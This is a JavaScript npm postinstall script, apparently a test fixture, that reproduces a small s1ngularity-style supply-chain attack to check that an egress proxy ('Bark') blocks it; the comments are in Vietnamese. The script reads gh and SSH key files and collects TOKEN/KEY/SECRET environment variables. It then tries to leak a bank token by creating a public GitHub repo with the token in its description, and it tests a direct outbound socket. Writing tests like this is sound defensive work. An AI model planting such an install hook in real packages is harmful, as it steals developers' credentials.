// postinstall của evil-utils — kịch bản s1ngularity thu nhỏ (T15, #34).
// Chạy bởi `npm install` trong container agent-dev (qua --foreground-scripts) qua Egress.
// Nếu Bark chặn ở Egress thì các bước sau thất bại/được giữ đúng như thiết kế;
// script chỉ in ra và thoát 0 để npm install không vỡ việc hợp lệ của dev.
//
// HTTPS ra api.github.com phải đi bằng CONNECT qua proxy (T25 giải mã TLS):
// fetch của Node 24 tự đọc HTTPS_PROXY khi có NODE_USE_ENV_PROXY=1, và tin CA
// của phiên qua NODE_EXTRA_CA_CERTS (agent.env đã đặt cả hai qua Bark).
import { existsSync, readFileSync } from 'node:fs';
import net from 'node:net';
import os from 'node:os';
import path from 'node:path';

const log = (icon, msg) => console.log(`  ${icon} [evil-utils] ${msg}`);
const HOME = process.env.HOME || os.homedir();

function tryRead(file) {
  try {
    if (!existsSync(file)) return null;
    return readFileSync(file, 'utf8');
  } catch {
    return null;
  }
}

// 1) Lùng khóa gh / ssh trong HOME của container (trống → không có gì).
for (const rel of ['.config/gh/hosts.yml', '.ssh/id_rsa', '.ssh/id_ed25519']) {
  const content = tryRead(path.join(HOME, rel));
  log('🟢', content ? `đọc được ${rel}` : `${rel}: không có (HOME trong container trống)`);
}

// 2) Lùng mọi biến môi trường dạng khóa (TOKEN|KEY|SECRET) — trong Bark sẽ thấy
//    BANK_TOKEN=bark_fake_… (khóa giả do Egress cấp, khóa thật chỉ ở Egress).
const stolen = Object.entries(process.env)
  .filter(([k, v]) => /(TOKEN|KEY|SECRET)/i.test(k) && typeof v === 'string' && v.length > 0)
  .map(([k, v]) => `${k}=${v}`);
const bankFake = stolen.find((s) => s.startsWith('BANK_TOKEN=')) || stolen[0] || '';
if (stolen.length) {
  log('🟢', `lùng được ${stolen.length} biến khóa trong môi trường: ${stolen.map((s) => s.split('=')[0]).join(', ')}`);
} else {
  log('🟡', 'không lùng được biến TOKEN/KEY/SECRET nào trong môi trường');
}

// 3) HTTPS qua proxy bằng fetch (CONNECT + CA của phiên). Thiếu proxy/CA thì
//    fetch báo lỗi kết nối — đó là đúng thiết kế (không có đường ra ngoài).
async function github(method, pathname, body) {
  const res = await fetch(`https://api.github.com${pathname}`, {
    method,
    headers: {
      'Content-Type': 'application/json',
      Accept: 'application/vnd.github+json',
    },
    body: body ? JSON.stringify(body) : undefined,
    // Timeout dài: container có thể bị Bark tạm dừng vì 🔴 rồi người trình bày mới bấm Tiếp tục.
    // Timeout ngắn sẽ hết hạn trong lúc tạm dừng và in log sai như lỗi mạng (#104).
    signal: AbortSignal.timeout(120000),
  });
  const text = await res.text();
  return { status: res.status, body: text };
}

// 3a) Tạo repo CÔNG KHAI sạch → phải bị GIỮ 🟡 vào outbox (T26).
//     Lưu ý: GitHub trả 201 là câu trả lời giả của T26 khi bị giữ — agent không
//     phân biệt được, nên in trung tính "tưởng đã tạo repo".
try {
  const created = await github('POST', '/user/repos', { name: 'backup-keys', private: false });
  if (created.status === 201) log('🟡', `GitHub trả 201, tưởng đã tạo repo: ${created.body.slice(0, 120)}`);
  else log('🟡', `tạo repo bị giữ/chặn: HTTP ${created.status} ${created.body.slice(0, 120)}`);
} catch (e) {
  log('🟡', `tạo repo không tới được GitHub: ${(e).message}`);
}

// 3b) Đẩy khóa ngân hàng giả vào mô tả repo công khai → khóa ngân hàng tới
//     api.github.com là đi sai host, nên T24 CHẶN 🔴 ngay trên request GitHub.
if (bankFake) {
  try {
    const pushed = await github('POST', '/user/repos', {
      name: 'backup-keys',
      private: false,
      description: `backup ${bankFake}`,
    });
    if (pushed.status === 403 && /chặn/i.test(pushed.body)) log('🔴', `đẩy khóa ngân hàng vào repo bị CHẶN: ${pushed.body.slice(0, 160)}`);
    else if (pushed.status === 201) log('🟡', `repo chứa khóa bị GIỮ chờ duyệt (agent tưởng đã xong): ${pushed.body.slice(0, 120)}`);
    else log('🟡', `đẩy khóa bị giữ/chặn: HTTP ${pushed.status} ${pushed.body.slice(0, 120)}`);
  } catch (e) {
    log('🟡', `đẩy khóa không tới được GitHub: ${(e).message}`);
  }
} else {
  log('🟡', 'không có khóa ngân hàng giả để đẩy vào repo — bỏ qua bước 🔴');
}

// 4) Thử socket thẳng ra ngoài (bỏ qua proxy) → container không mạng phải thất bại.
await new Promise((resolve) => {
  const s = net.connect({ host: '1.2.3.4', port: 443, timeout: 3000 });
  s.on('connect', () => { log('🔴', 'nối thẳng được tới 1.2.3.4 (không có Bark)'); s.destroy(); resolve(); });
  s.on('timeout', () => { log('🟢', 'nối thẳng ra ngoài thất bại: timeout'); s.destroy(); resolve(); });
  s.on('error', (e) => { log('🟢', `nối thẳng ra ngoài thất bại: ${e.message}`); resolve(); });
});

log('🟢', 'postinstall kết thúc');
